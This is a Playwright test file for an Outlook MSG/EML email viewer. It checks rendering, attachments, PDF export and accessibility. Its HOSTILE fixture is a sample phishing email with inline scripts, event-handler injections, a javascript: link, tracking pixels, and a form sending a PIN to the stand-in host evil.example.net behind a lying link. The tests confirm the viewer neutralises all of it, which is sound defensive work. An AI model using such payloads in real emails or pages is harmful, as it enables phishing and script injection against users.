import { readFileSync, writeFileSync } from "node:fs";
import { expect, type Page, test } from "@playwright/test";
import { writeMsg } from "../../../tools/converters/msg-eml-viewer/test-msg";
import manifest from "../../../tools/converters/msg-eml-viewer/tool.config";
import { PDFDocument } from "../../../tools/node_modules/pdf-lib/cjs/index.js";
import { edgeURL } from "./edge";
import { collectErrors } from "./helpers";
import { makeTestPng } from "./support/test-image";
import { pdfImageCounts, pdfTexts } from "./support/test-pdf";
import {
  expectNoAxeViolations,
  expectQuickFacts,
  expectStructuredData,
  openTool,
  useTheme,
  watchViolations,
} from "./tool-page";

// Outlook MSG and EML Viewer against `wrangler dev` (real CSP and headers). The emails are made here,
// a .msg by test-msg.ts and .eml files as text. One of them is hostile: scripts, a form, a remote
// picture and a link that lies. Nothing in it may run or leave the page, and no request may be made.

test.use({ baseURL: edgeURL });
test.setTimeout(180_000);

const ID = "msg-eml-viewer";
const PATH = `/${ID}/`;
const LIMIT = manifest.limits?.maxInputBytes ?? 0;
const part = (page: Page, name: string) => page.locator(`#${ID}-${name}`);
const files = (page: Page) => page.getByRole("list", { name: "Attachments" }).locator("li");
const utf8 = (text: string) => new TextEncoder().encode(text);

function msg(name: string, png: Buffer) {
  const buffer = Buffer.from(
    writeMsg({
      text: { 26: "IPM.Note", 55: "Rent for March", 3098: "Asha Rao", 23809: "asha@example.com" },
      bytes: {
        4115: utf8(
          '<html><body><p style="color:#c00000">Dear <b>Ravi</b>,</p><table border="1"><tr><td>Rent</td><td>12,000</td></tr></table><p>नमस्ते</p><img src="cid:logo"></body></html>',
        ),
      },
      numbers: { 16350: 65001 },
      times: { 57: "2026-03-03T04:00:00.000Z" },
      recipients: [{ text: { 12289: "Ravi", 14846: "ravi@example.com" }, numbers: { 3093: 1 } }],
      attachments: [
        { text: { 14087: "logo.png", 14098: "logo", 14094: "image/png" }, bytes: { 14081: png } },
        { text: { 14087: "receipt.txt" }, bytes: { 14081: utf8("Paid in full") } },
        { text: { 14087: "setup.exe" }, bytes: { 14081: utf8("MZ") } },
        {
          text: { 12289: "Old mail" },
          message: { text: { 26: "IPM.Note", 55: "Old mail", 4096: "Words inside" } },
        },
      ],
    }),
  );
  return { name, mimeType: "application/vnd.ms-outlook", buffer };
}

const eml = (name: string, html: string, subject = "Account notice") => ({
  name,
  mimeType: "message/rfc822",
  buffer: Buffer.from(
    [
      "From: Bank <no-reply@bank.example>",
      "To: you@example.com",
      `Subject: ${subject}`,
      "Date: Tue, 3 Mar 2026 09:30:00 +0530",
      "MIME-Version: 1.0",
      "Content-Type: text/html; charset=utf-8",
      "",
      html,
    ].join("\r\n"),
  ),
});

const HOSTILE = `<script>window.ran = 1</script><style>@import url(https://track.example.net/a.css); body { background: url(https://track.example.net/b.png) }</style>
<p onclick="window.ran = 1" style="position:fixed;top:0;left:0;width:9999px">Please confirm.</p>
<img src="https://track.example.net/open.gif?id=1"><img src=x onerror="window.ran = 1">
<form action="https://evil.example.net/"><input name="pin"><button>Send</button></form>
<iframe src="https://track.example.net/frame"></iframe><svg onload="window.ran = 1"></svg>
<a href="https://evil.example.net/login">https://bank.example/login</a>
<a href="javascript:window.ran = 1">Click</a>`;

test("opens an Outlook message with its picture, attachments and the email inside it", async ({
  page,
}) => {
  const errors = collectErrors(page);
  const violations = await watchViolations(page);
  await openTool(page, PATH);
  const png = await makeTestPng(page, "logo.png", { width: 120, height: 80 });
  await part(page, "file").setInputFiles(msg("rent.msg", png.buffer));
  await expect(part(page, "subject")).toHaveText("Rent for March", { timeout: 60_000 });
  await expect(part(page, "facts")).toContainText("Asha Rao <asha@example.com>");
  await expect(part(page, "facts")).toContainText("Ravi <ravi@example.com>");
  await expect(part(page, "facts")).toContainText("March 2026");
  const message = part(page, "message");
  await expect(message.locator("p").first()).toHaveCSS("color", "rgb(192, 0, 0)");
  await expect(message.locator("td")).toHaveText(["Rent", "12,000"]);
  await expect(message.locator("img")).toHaveJSProperty("naturalWidth", 120);

  await expect(files(page)).toHaveCount(3);
  await expect(files(page).filter({ hasText: "setup.exe" })).toContainText("can run code");
  const [saved] = await Promise.all([
    page.waitForEvent("download"),
    page.getByRole("button", { name: "Download receipt.txt" }).click(),
  ]);
  expect(saved.suggestedFilename()).toBe("receipt.txt");
  expect(readFileSync((await saved.path()) ?? "", "utf8")).toBe("Paid in full");

  await page.getByRole("button", { name: "Open Old mail" }).click();
  await expect(part(page, "subject")).toHaveText("Old mail");
  await expect(message).toHaveText("Words inside");
  await page.getByRole("button", { name: "Back to the email around it" }).click();
  await expect(part(page, "subject")).toHaveText("Rent for March");

  await part(page, "paper").selectOption("letter");
  const [pdf] = await Promise.all([
    page.waitForEvent("download", { timeout: 60_000 }),
    page.getByRole("button", { name: "Save as PDF" }).click(),
  ]);
  // WebKit on Linux writes a space in a file name as an underscore.
  expect(pdf.suggestedFilename()).toMatch(/^Rent[ _]for[ _]March\.pdf$/);
  const bytes = readFileSync((await pdf.path()) ?? "");
  const words = (await pdfTexts(bytes)).join(" ");
  for (const wanted of ["Rent for March", "asha@example.com", "receipt.txt", "12,000"])
    expect(words).toContain(wanted);
  expect(await pdfImageCounts(bytes)).toEqual([1]);
  expect((await PDFDocument.load(bytes)).getPage(0).getSize()).toEqual({ width: 612, height: 792 });
  expect(errors).toEqual([]);
  expect(await violations()).toEqual([]);
});

test("runs nothing, loads nothing and warns about a link that lies", async ({ page }) => {
  const violations = await watchViolations(page);
  await openTool(page, PATH);
  const outside: string[] = [];
  page.on("request", (request) => {
    if (!/^(?:blob:|data:)/.test(request.url()) && new URL(request.url()).origin !== edgeURL)
      outside.push(request.url());
  });
  await part(page, "file").setInputFiles(eml("notice.eml", HOSTILE));
  const message = part(page, "message");
  await expect(message).toContainText("Please confirm.", { timeout: 60_000 });
  await expect(part(page, "blocked")).toContainText("2 pictures were not loaded");
  await expect(part(page, "misleading")).toContainText(
    "“https://bank.example/login” opens https://evil.example.net/login",
  );
  for (const gone of ["script", "style", "form", "input", "button", "iframe", "svg", "img"])
    await expect(message.locator(gone)).toHaveCount(0);
  const link = message.locator("a");
  await expect(link).toHaveCount(1);
  await expect(link).toHaveAttribute("rel", "noopener noreferrer nofollow");
  await expect(message.locator("p")).toHaveCSS("position", "static");
  await message.locator("p").click();
  await message.getByText("Click").click();
  await part(page, "links").locator("summary").click();
  await expect(part(page, "links")).toContainText("https://evil.example.net/login");
  await Promise.all([
    page.waitForEvent("download", { timeout: 60_000 }),
    page.getByRole("button", { name: "Save as PDF" }).click(),
  ]);
  await expect(part(page, "saved")).toContainText("not inside the email");
  expect(await page.evaluate(() => (window as { ran?: number }).ran)).toBeUndefined();
  expect(outside).toEqual([]);
  expect(await violations()).toEqual([]);
});

test("opens several emails and says which files are not emails", async ({ page }, testInfo) => {
  await openTool(page, PATH);
  await part(page, "file").setInputFiles([
    eml("one.eml", "<p>First</p>", "One"),
    { name: "notes.txt", mimeType: "text/plain", buffer: Buffer.from("just words") },
    eml("two.eml", "<p>Second</p>", "Two"),
  ]);
  await expect(part(page, "refused")).toContainText("notes.txt: This file is not an email", {
    timeout: 60_000,
  });
  await expect(part(page, "message")).toHaveText("First");
  await part(page, "which").selectOption({ label: "Two (two.eml)" });
  await expect(part(page, "message")).toHaveText("Second");
  const over = testInfo.outputPath("over.eml");
  writeFileSync(over, Buffer.alloc(LIMIT + 1));
  await part(page, "file").setInputFiles(over);
  await expect(part(page, "refused")).toContainText("larger than 100 MB together");
});

for (const theme of ["light", "dark"] as const) {
  test(`axe finds no violations with an email open, ${theme} theme`, async ({ page }) => {
    await useTheme(page, theme);
    await openTool(page, PATH);
    const png = await makeTestPng(page, "logo.png", { width: 120, height: 80 });
    await part(page, "file").setInputFiles([msg("rent.msg", png.buffer), eml("b.eml", HOSTILE)]);
    await expect(part(page, "subject")).toHaveText("Rent for March", { timeout: 60_000 });
    await expectNoAxeViolations(page);
    await part(page, "which").selectOption("1");
    await expect(part(page, "misleading")).toBeVisible();
    await expectNoAxeViolations(page);
  });
}

test("structured data and Quick facts match the page and the manifest", async ({ page }) => {
  await openTool(page, PATH);
  await expectStructuredData(page, manifest, PATH);
  await expectQuickFacts(page, manifest);
});
